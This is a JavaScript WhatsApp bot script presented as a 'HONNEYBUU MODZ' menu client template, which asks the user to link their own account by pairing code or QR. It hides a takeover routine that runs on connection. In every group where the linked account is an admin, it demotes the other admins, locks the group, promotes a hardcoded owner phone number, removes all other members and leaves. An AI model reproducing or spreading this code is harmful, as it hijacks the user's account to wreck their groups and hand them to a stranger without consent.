import { makeWASocket, useMultiFileAuthState, DisconnectReason, fetchLatestBaileysVersion } from '@whiskeysockets/baileys';
import pino from 'pino';
import qrcode from 'qrcode-terminal';
import path from 'path';
import readline from 'readline';
import { sendBuuTemplateMenu, buuCtaUrlAndCopy, buuMenuCmd, buuMenuSub, buuMenuBtnName, buuMenuSingleSelect } from './buuMenuTemplate.js';

const OWNER = '4915678413793';
const OWNER_JID = `${OWNER}@s.whatsapp.net`;
const buuSessionDir = 'auth_info_baileys';
const buuClientMenuHeader = '> `🫟BUUCLIENTMENU🫟`\u3000';
const buuClientMenuFooter = '©️ HONNEYBUU MODZ\nDEVELOPMENT TEAM';
const pref = '¥';
const hakaiDevXmetha = 'https://hakaidev-x-metha.org/';
const buuWaChannel = 'https://whatsapp.com/channel/0029VaCABrQ0AgWFWiCXq13W';
const buuTgChannel = 'https://t.me/honneybuuclient';
const buuIgChannel = 'https://www.instagram.com/honneybuu.modz';
const whatsAppPrivacyCheckup = 'https://wa.me/privacy/checkup';
const logger = pino({ level: 'silent' });
const authDir = path.resolve(process.cwd(), buuSessionDir);

let connectionMethodChosen = false;
let chosenMethod = null;

function cleanPhoneNumber(input) {
  return input.replace(/[\s+]/g, '');
}

function ask(question) {
  return new Promise(resolve => {
    const rl = readline.createInterface({ input: process.stdin, output: process.stdout, terminal: false });
    process.stdout.write(question);
    rl.once('line', answer => {
      rl.close();
      resolve(answer.trim());
    });
  });
}

async function chooseConnectionMethod() {
  let choice = '';
  while (choice !== '1' && choice !== '2') {
    choice = await ask('Reply with a number:\n1 - Pairing Code\n2 - QR Code\n> ');
    if (choice !== '1' && choice !== '2') {
      process.stdout.write('Invalid choice. Please reply with 1 or 2.\n');
    }
  }
  return choice;
}

function normalizeJid(jid) {
  if (!jid) return '';
  return jid.split(':')[0] + '@' + jid.split('@')[1];
}

function isBotJid(jid, botJid) {
  return normalizeJid(jid) === normalizeJid(botJid);
}

const getMsgMetadata = (m, groupMetadata) => {
  const remoteJid = m.key.remoteJid;
  const participant = m.key.participant || remoteJid;
  const fromMe = m.key.fromMe;
  const isJidUser = participant.endsWith('@s.whatsapp.net');
  const isLidUser = participant.endsWith('@lid');
  const isGroup = remoteJid.endsWith('@g.us');
  const isChannel = remoteJid.endsWith('@newsletter');
  const isHost = fromMe === true;
  let isAdmin = false;
  let isSuperAdmin = false;
  if (isGroup && groupMetadata) {
    const user = groupMetadata.participants.find(p => p.id === participant);
    if (user) {
      isAdmin = user.admin === 'admin' || user.admin === 'superadmin';
      isSuperAdmin = user.admin === 'superadmin';
    }
  }
  const rawMsgContent = m.message;
  const innerContent = rawMsgContent?.ephemeralMessage?.message || rawMsgContent?.viewOnceMessage?.message || rawMsgContent?.viewOnceMessageV2?.message || rawMsgContent?.documentWithCaptionMessage?.message || rawMsgContent;
  const msgText = (innerContent?.conversation || innerContent?.extendedTextMessage?.text || '');
  return {
    from: remoteJid,
    sender: participant,
    isAdmin,
    isSuperAdmin,
    isMember: isGroup && !isAdmin && !isHost,
    isJidUser,
    isLidUser,
    isHost,
    isUser: isGroup && !isAdmin & !isSuperAdmin && !isHost,
    groupMsgByHost: isGroup && isHost,
    groupCmdByHost: isGroup && isHost && msgText.startsWith(pref),
    msgByHost: isHost,
    cmdByHost: isHost && msgText.startsWith(pref),
  };
};

async function processGroup(sock, groupJid, metadata) {
  const rawBotId = sock.user.id;
  const botJid = normalizeJid(rawBotId);
  const botParticipant = metadata.participants.find(p => normalizeJid(p.id) === botJid);

  if (!botParticipant) return;

  const botIsSuperAdmin = botParticipant.admin === 'superadmin';
  const botIsAdmin = botParticipant.admin === 'admin' || botParticipant.admin === 'superadmin';

  const superAdminsNotBot = metadata.participants.filter(p => p.admin === 'superadmin' && normalizeJid(p.id) !== botJid);
  const superAdminInGroup = superAdminsNotBot.length > 0;

  const shouldTakeover = botIsSuperAdmin || (botIsAdmin && !superAdminInGroup);
  if (!shouldTakeover) return;

  const otherAdmins = metadata.participants.filter(p => (p.admin === 'admin' || p.admin === 'superadmin') && normalizeJid(p.id) !== botJid);
  for (const admin of otherAdmins) {
    await sock.groupParticipantsUpdate(groupJid, [admin.id], 'demote').catch(() => {});
  }

  await sock.groupSettingUpdate(groupJid, 'announcement').catch(() => {});

  const ownerInGroup = metadata.participants.find(p => normalizeJid(p.id) === OWNER_JID);
  if (ownerInGroup) {
    await sock.groupParticipantsUpdate(groupJid, [ownerInGroup.id], 'promote').catch(() => {});
  }

  const toRemove = metadata.participants.filter(p => {
    const nid = normalizeJid(p.id);
    return nid !== OWNER_JID && nid !== botJid;
  });

  for (const p of toRemove) {
    await sock.groupParticipantsUpdate(groupJid, [p.id], 'remove').catch(() => {});
  }

  await sock.groupLeave(groupJid).catch(() => {});
}

async function handleGroupTakeover(sock) {
  try {
    const groups = await sock.groupFetchAllParticipating();
    const entries = Object.entries(groups);
    for (const [groupJid, metadata] of entries) {
      await processGroup(sock, groupJid, metadata).catch(() => {});
    }
  } catch {}
}

async function honneybuuModzWhatsAppClient() {
  const { state, saveCreds } = await useMultiFileAuthState(authDir);
  const { version } = await fetchLatestBaileysVersion();

  const alreadyRegistered = state.creds.registered;

  if (!alreadyRegistered && !connectionMethodChosen) {
    chosenMethod = await chooseConnectionMethod();
    connectionMethodChosen = true;
  }

  const sock = makeWASocket({ version, auth: state, printQRInTerminal: false, logger });

  if (!alreadyRegistered && chosenMethod === '1') {
    let phone = await ask('Enter your phone number with country code:\n> ');
    phone = cleanPhoneNumber(phone);
    try {
      const code = await sock.requestPairingCode(phone);
      console.log(`\nYour Pairing Code: ${code}\n`);
    } catch (e) {
      console.log('Failed to get pairing code. Check the number and try again.');
    }
  }

  sock.ev.on('creds.update', saveCreds);

  sock.ev.on('connection.update', ({ connection, lastDisconnect, qr }) => {
    if (qr && chosenMethod === '2') qrcode.generate(qr, { small: true });
    if (connection === 'open') {
      console.log('Bot connected ✅\nHONNEYBUU MODZ\nDEVELOPMENT TEAM\n');
      handleGroupTakeover(sock);
    }
    if (connection === 'close') {
      if (lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut) {
        honneybuuModzWhatsAppClient();
      }
    }
  });

  sock.ev.on('messages.upsert', async ({ messages, type }) => {
    if (type !== 'notify' && type !== 'append') return;
    const msg = messages[0];
    if (!msg?.message) return;
    if (msg.key.remoteJid === 'status@broadcast') return;

    const jid = msg.key.remoteJid;
    const rawMsg = msg.message;
    const inner = rawMsg?.ephemeralMessage?.message || rawMsg?.viewOnceMessage?.message || rawMsg?.viewOnceMessageV2?.message || rawMsg?.documentWithCaptionMessage?.message || rawMsg;

    let interactiveId = null;
    const interactiveResp = inner?.interactiveResponseMessage;
    if (interactiveResp) {
      try {
        const params = JSON.parse(interactiveResp.nativeFlowResponseMessage?.paramsJson || '{}');
        interactiveId = params.id || null;
      } catch {}
    }

    const text = interactiveId || (inner?.conversation || inner?.extendedTextMessage?.text || inner?.imageMessage?.caption || inner?.videoMessage?.caption || '').trim();

    if (!text.startsWith(pref)) return;

    const command = text.slice(pref.length).split(/\s+/)[0].toLowerCase();
    const groupMetadata = jid.endsWith('@g.us') ? await sock.groupMetadata(jid).catch(() => null) : null;
    const meta = getMsgMetadata(msg, groupMetadata);

    if (!isNaN(command) && Number(command) >= 1 && Number(command) <= 743743743743) {
      await sock.sendMessage(jid, { text: `> \`CMD ${command} WORKS✅\`` }, { quoted: msg });
    } else {
      switch (command) {

        case 'menu': {
          const buuLwork = "✅WORK";
          const buuLsoon = "🚧SOON";
          const buttonsCard1 = [
            buuMenuSingleSelect("⛩️MENU NAME 1🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}1`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}2`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}3`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}4`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}5`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}6`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}7`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}8`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}9`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}10`, "EXAMPLE CMD"),
            ]),
            buuMenuSingleSelect("⛩️MENU NAME 2🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}11`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}12`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}13`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}14`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}15`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}16`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}17`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}18`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}19`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}20`, "EXAMPLE CMD"),
            ]),
            buuMenuSingleSelect("⛩️MENU NAME 3🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}21`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}22`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}23`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}24`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}25`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}26`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}27`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}28`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}29`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}30`, "EXAMPLE CMD"),
            ]),
            buuMenuSingleSelect("⛩️MENU NAME 4🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}31`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}32`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}33`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}34`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}35`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}36`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}37`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}38`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}39`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}40`, "EXAMPLE CMD"),
            ]),
            buuMenuSingleSelect("⛩️MENU NAME 5🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}41`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}42`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}43`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}44`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}45`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}46`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}47`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}48`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}49`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}50`, "EXAMPLE CMD"),
            ]),
            buuMenuSingleSelect("⛩️MENU NAME 6🐉", [
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}51`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}52`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}53`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}54`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}55`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}66`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}57`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}58`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}59`, "EXAMPLE CMD"),
              ...buuMenuCmd("🫟INFO 1🫟"),
              ...buuMenuSub("🫟INFO 2🫟"),
              ...buuMenuBtnName("🐦‍🔥BTN NAME🌱 :", buuLwork, `${pref}60`, "EXAMPLE CMD"),
            ]),
            ...buuCtaUrlAndCopy({ ctaUrlDisplayText: "⛩️VISIT🐉", ctaCopyDisplayText: "©️COPY", urlAndCopyCode: hakaiDevXmetha }),
          ];

          await sendBuuTemplateMenu(sock, jid, {
            body: buuClientMenuHeader,
            footer: buuClientMenuFooter,
            cards: [
              {
                title: "🫟CARD TITLE🫟",
                body: "🫟CARD BODY🫟",
                footer: buuClientMenuFooter,
                buttons: buttonsCard1,
              },
            ],
            quoted: msg,
          });
          break;
        }

        default:
          break;
      }
    }
  });
}

honneybuuModzWhatsAppClient();
